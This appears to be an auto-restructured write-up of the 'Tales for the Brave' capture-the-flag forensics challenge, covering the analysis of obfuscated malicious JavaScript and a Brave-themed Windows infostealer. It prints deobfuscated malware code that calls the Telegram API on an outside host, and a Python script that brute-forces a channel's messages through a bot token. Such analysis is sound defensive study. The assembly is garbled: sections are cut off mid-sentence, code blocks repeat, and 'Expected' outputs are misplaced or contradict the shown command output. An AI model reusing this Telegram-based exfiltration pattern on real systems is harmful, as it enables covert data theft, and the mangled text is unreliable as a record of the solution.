# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84EEA2FA5A51513F`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: forensics/Tales for the Brave/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/Tales%20for%20the%20Brave/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Tales for the Brave 7th December 2024 Prepared By: rasti Challenge Author(s): connar, rasti Difficulty: Medium

## Concept

Loading the binary into ghidra, we open the function 0x1400110bc which looks as following: Even though this function is labeled by Ghidra as the main function, it seems that it does not implement any malicious functionality but instead, it initializes the environment for the actual binary to run. We can explore a few of the functions being called but we will quickly realize that identifying what the malware does via static analysis will be a very hard task to accomplish. It turns out that this is a self-contained .NET application with AOT compilation. It is really tedious to reverse engineer such binaries without their symbols because the source code of the used DLLs is embedded into the bin

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Examining DevTools to find potential malicious JavaScript
- Basic knowledge of symmetric encryption cryptographic schemes
- Basic knowledge of Telegram API
- Know how to do dynamic analysis

## Tools

curl, python, strings, file, cyberchef, ghidra, docker, dig

## Phases

### analysis: Stage 1 Deobfuscation

Let us extract the obfuscated JS code. An experienced eye will notice that the string encryption technique is used to obfuscate the actual methods being called from the CryptoJS library. _$_9b39 is the array that stores the decrypted strings. Let us print the decrypted strings, even though it is not mandatory for the deobfuscation of the first stage. From the strings, we conclude that the second stage is encrypted with AES. The key and the iv are hardcoded inside the first stage. Let us change e

```javascript
var _$_9b39 = (function(n, w) {
    var r = n.length;
    var j = [];
    for (var e = 0; e  ... \u0063\u0098")))
}, CryptoJS[_$_9b39[4]][_$_9b39[3]][_$_9b39[2]](btoa(unescape("\u00D9\u0039\u009D\u003C\u00D8\u005E\u0089\u0083\u0033\u00E8\u005B\u0028\u000B\u0068\u0031\u0022\u00F3\u00FB\u0018\u0078\u0075\u0028\u0021\u001C"))), {
    iv: CryptoJS[_$_9b39[4]][_$_9b39[3]][_$_9b39[2]](btoa(unescape("\u0039\u0060\u00FB\u0032\u0053\u00DF\u0092\u00A9\u006D\u00C4\u0015\u0004\u005E\u0070\u003B\u0035")))
}).toString(CryptoJS[_$_9b39[4]][_$_9b39[5]]));
```

### analysis: Stage 1 Deobfuscation (command 2)

Let us extract the obfuscated JS code. An experienced eye will notice that the string encryption technique is used to obfuscate the actual methods being called from the CryptoJS library. _$_9b39 is the array that stores the decrypted strings. Let us print the decrypted strings, even though it is not mandatory for the deobfuscation of the first stage. From the strings, we conclude that the second stage is encrypted with AES. The key and the iv are hardcoded inside the first stage. Let us change e

```javascript
console.log(CryptoJS[_$_9b39[1]][_$_9b39[0]]({ciphertext:CryptoJS[_$_9b39[4]][_$_9b39[3]][_$_9b39[2]](btoa(unescape("\u0062\u00FB\u0033\u00C0 ...  ... \u0070\u0065\u000F")))},CryptoJS[_$_9b39[4]][_$_9b39[3]][_$_9b39[2]](btoa(unescape("\u00DB\u00ED\u0098\u006C\u00B1\u0089\u00A1\u0047\u0095\u00F2\u008A\u00B3\u0017\u00AF\u004C\u002D\u00B2\u0007\u0037\u0029\u00CF\u0054\u00BC\u0093"))),{iv:CryptoJS[_$_9b39[4]][_$_9b39[3]][_$_9b39[2]](btoa(unescape("\u00E4\u0075\u0026\u0014\u00CA\u004A\u0037\u002F\u0038\u0009\u00FC\u00C6\u000D\u0009\u0030\u008A")))}).toString(CryptoJS[_$_9b39[4]][_$_9b39[5]]));
```

### analysis: Stage 2 Deobfuscation

Even though we can understand that it is JavaScript code, it is still far from readable. Let us beautify it so we can read it and understand the behaviour of the malicious code. By carefully reading the beautified source, we notice the following: Again, the string encryption obfuscation technique is used to hide the names of the methods that are called. Note that, console.log treats the percentage symbol as a placeholder for format specifier. For example:* Output: Therefore, we should take this

```javascript
const emailField = document[_$_8b18[3]](_$_8b18[2]);
const descriptionField = document[_$_8b18[3]](_$_8b18[4]);
let isValid = true;
if (!emailField[_$_8b18[5]]) {
    emailField[_$_8b18[8]][_$_8b18[7]](_$_8b18[6]);
    isValid = false;
    setTimeout(() => {
        return emailField[_$_8b18[8]][_$_8b18[9]](_$_8b18[6])
    }, 500)
};
if (!isValid) {
    return
};
const emailValue = emailField[_$_8b18[5]];
const specialKey = emailValue[_$_8b18[11]](_$_8b18[10])[0];
const desc = parseInt(descriptionField[_$_8b18[5]], 10);
f(specialKey, desc)
```

**Expected:** %
%
%%%
...
['nZiIjaXAVuzO4aBCf5eQ5ifQI7rUBI3qy/5t0Djf0pG+tCL3Y2bKBCFIf3TZ0Q==', 's3cur3k3y', 'Base64', 'enc', 'toString', '', 'join', 'SHA256', '18m0oThLAr5NfLP4hTycCGf0BIu0dG+P/1xvnW6O29g=', 'Utf8', 'parse', 'decrypt', 'RC4Drop', 'https://api.telegram.org', 'fromCharCode', 'onreadystatechange', 'readyState', 'DONE', 'responseText', 'text', 'result', 'log', 'replace', 'location', 'Form submitted!', 'GET', 'forwardMessage?chat_id=', '&from_chat_id=', '&message_id=5', 'open', 'send']

### analysis: Stage 2 Deobfuscation (command 2)

Even though we can understand that it is JavaScript code, it is still far from readable. Let us beautify it so we can read it and understand the behaviour of the malicious code. By carefully reading the beautified source, we notice the following: Again, the string encryption obfuscation technique is used to hide the names of the methods that are called. Note that, console.log treats the percentage symbol as a placeholder for format specifier. For example:* Output: Therefore, we should take this

```javascript
console.log("%");
console.log("%%");
console.log("%%%%%");
```

**Expected:** %
%
%%%
...
['nZiIjaXAVuzO4aBCf5eQ5ifQI7rUBI3qy/5t0Djf0pG+tCL3Y2bKBCFIf3TZ0Q==', 's3cur3k3y', 'Base64', 'enc', 'toString', '', 'join', 'SHA256', '18m0oThLAr5NfLP4hTycCGf0BIu0dG+P/1xvnW6O29g=', 'Utf8', 'parse', 'decrypt', 'RC4Drop', 'https://api.telegram.org', 'fromCharCode', 'onreadystatechange', 'readyState', 'DONE', 'responseText', 'text', 'result', 'log', 'replace', 'location', 'Form submitted!', 'GET', 'forwardMessage?chat_id=', '&from_chat_id=', '&message_id=5', 'open', 'send']

### analysis: Stage 2 Deobfuscation (command 3)

Even though we can understand that it is JavaScript code, it is still far from readable. Let us beautify it so we can read it and understand the behaviour of the malicious code. By carefully reading the beautified source, we notice the following: Again, the string encryption obfuscation technique is used to hide the names of the methods that are called. Note that, console.log treats the percentage symbol as a placeholder for format specifier. For example:* Output: Therefore, we should take this

```javascript
const emailField = document.getElementById('email');
const descriptionField = document.getElementById('descriptionField');
let isValid = true;

if (!emailField.value) {
    emailField.classList.add('shake');
    isValid = false;
    setTimeout(() => {
        return emailField.classList.remove('shake')
    }, 500)
}

if (!isValid) {
    return;
};

const emailValue = emailField.value;
const specialKey = emailValue.split('@')[0];
const desc = parseInt(descriptionField.value, 10);

f(specialKey, desc);
```

**Expected:** %
%
%%%
...
['nZiIjaXAVuzO4aBCf5eQ5ifQI7rUBI3qy/5t0Djf0pG+tCL3Y2bKBCFIf3TZ0Q==', 's3cur3k3y', 'Base64', 'enc', 'toString', '', 'join', 'SHA256', '18m0oThLAr5NfLP4hTycCGf0BIu0dG+P/1xvnW6O29g=', 'Utf8', 'parse', 'decrypt', 'RC4Drop', 'https://api.telegram.org', 'fromCharCode', 'onreadystatechange', 'readyState', 'DONE', 'responseText', 'text', 'result', 'log', 'replace', 'location', 'Form submitted!', 'GET', 'forwardMessage?chat_id=', '&from_chat_id=', '&message_id=5', 'open', 'send']

### analysis: Analyzing the malicious behaviour

It turns out that f contains the main functionality of the malicious code. Let us analyze it thoroughly: Our special key (oferkfer) is compared against the value returned from G("s3cur3k3y"). A sequence array (which we will analyze later) is SHA256-hashed and base64-encoded and compared against the value 18m0oThLAr5NfLP4hTycCGf0BIu0dG+P/1xvnW6O29g=. If the two comparisons return true, the enc_token is decrypted and appended to the HOST variable. It looks like the JavaScript code makes a request

```javascript
var sequence = [];;

function l() {
    sequence.push(this.id);
};;
var _$_ead6 = ['\x69\x6E\x70\x75\x74\x5B\x63\x6C\x61\x73\x73\x3D\x63\x62\x5D', '\x71\x75\x65\x72\x79\x53\x65\x6C\x65\x63\x74\x6F\x72\x41\x6C\x6C', '\x6C\x65\x6E\x67\x74\x68', '\x63\x68\x61\x6E\x67\x65', '\x61\x64\x64\x45\x76\x65\x6E\x74\x4C\x69\x73\x74\x65\x6E\x65\x72'];
var checkboxes = document[_$_ead6[1]](_$_ead6[0]);
for (var i = 0; i < checkboxes[_$_ead6[2]]; i++) {
    checkboxes[i][_$_ead6[4]](_$_ead6[3], l)
}
```

**Expected:** returned from G("s3cur3k3y").

### analysis: Analyzing the malicious behaviour (command 2)

It turns out that f contains the main functionality of the malicious code. Let us analyze it thoroughly: Our special key (oferkfer) is compared against the value returned from G("s3cur3k3y"). A sequence array (which we will analyze later) is SHA256-hashed and base64-encoded and compared against the value 18m0oThLAr5NfLP4hTycCGf0BIu0dG+P/1xvnW6O29g=. If the two comparisons return true, the enc_token is decrypted and appended to the HOST variable. It looks like the JavaScript code makes a request

```javascript
var sequence = [];;

function l() {
    sequence.push(this.id);
};;

var checkboxes = document['querySelectorAll']('input[class=cb]');
for (var i = 0; i < checkboxes['length']; i++) {
    checkboxes[i]['addEventListener']('change', l)
}
```

**Expected:** returned from G("s3cur3k3y").

### analysis: Finding the Telegram channel invite link

The request is being made with the following line: To replicate the request, we know the message_id should be $5$ and the channel_id should be -1002496072246. The chat_id is the only parameter that is not hardcoded and looks like it depends on the user input. More specifically, it is the value extracted from the description field. Looking at the official Telegram API docs for the /forwardMessage endpoint, we can read what each parameter is used for: channel_id is the channel which the original m

```javascript
xhr.open("GET", HOST + String.fromCharCode(0x2f) + "forwardMessage?chat_id=" + icd + "&from_chat_id=" + channel_id + "&message_id=5");
```

### exfiltration: Extracting the channel's chat history

The message containing the channel invite link has an id of $5$ which makes us think that the next message should have a message_id of $6$, and so on. Let us create a python script to bruteforce all the messages from this channel. Even though, there is already a script that does this job, we will showcase our own. Initially, we ran the script without the elif branch and the script threw us an error. By reading the messages until there, we see: Interesting. Their reliance on Brave works in our fa

```python
import requests

URL = 'https://api.telegram.org/bot'
token = <REDACTED_SECRET>'
channel_id = -1002496072246
chat_id = "your_chat_id"

for message_id in range(1, 20):
    response = requests.get(f'{URL}{token}/forwardMessage', params={'chat_id': chat_id, 'from_chat_id': channel_id, 'message_id': message_id}).json()
    if response['ok']:
        res = response['result']
        if 'text' in res:
            print(f"[+] message_id = {message_id} | message body : {res['text'].encode()}")
        elif 'document' in res:
            print(f"[+] message_id = {message_id} | file id : \"{res['document']['file_id']}\"")
```

**Expected:** [+] message_id = 2 | message body : b'Operation Eldoria is progressing as planned. The dissidents are becoming too confident, thinking they are untouchable behind "secure" tools. As protestors, they have flocked to Brave because it\'s open source, but that might cost them their privacy.'
[+] message_id = 3 | message body : b'Interesting. Their reliance on Brave works in our favor. Send over the tool and a brief summary of its capabilities.'
[+] message_id = 4 | message body : b'Oh! We should not forget to send the invitation link for this channel to the website so the rest of the parties can join. Coordination is key, and they\xe2\x80\x99ll need access to our updates and tools like Brave.'
[+] message_id = 5 | message body : b'https://t.me/+_eYUKZwn-p45OGNk'
[+] message_id = 6 | file id : "BQACAgQAAyEFAASUxwo2AAMGZ3ewigLEBdK_BMjb806epBJtAVUAAs4YAALNMcBT0DBTt6JgX1k2BA"
[+] message_id = 7 | message body : b"This is the tool. Details:\n\n- Targets only Brave Browser users.\n- Exfiltrates

### analysis: Analyzing the malicious executable

Let us go ahead and extract the downloaded .zip file. Even though the archive is encrypted with a password, going through the chat messages we find the messages below: [Message 8] :: Please send over the archive password. [Message 9] :: Oh, yes! It is dr4g0nsh34rtb3l0ngst0m4l4k4r Entering dr4g0nsh34rtb3l0ngst0m4l4k4r as the zip password, we successfully extract the archive contents. It's a 2.5 MB PE32+ executable named after the popular browser - Brave. By running strings on it we do not find an

```bash
file Brave.exe
Brave.exe: PE32+ executable (console) x86-64, for MS Windows
```

**Expected:** Brave.exe: PE32 executable (console) Intel 80386 Mono/.Net assembly, for MS Windows

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `forensics/Tales for the Brave/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/Tales%20for%20the%20Brave/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
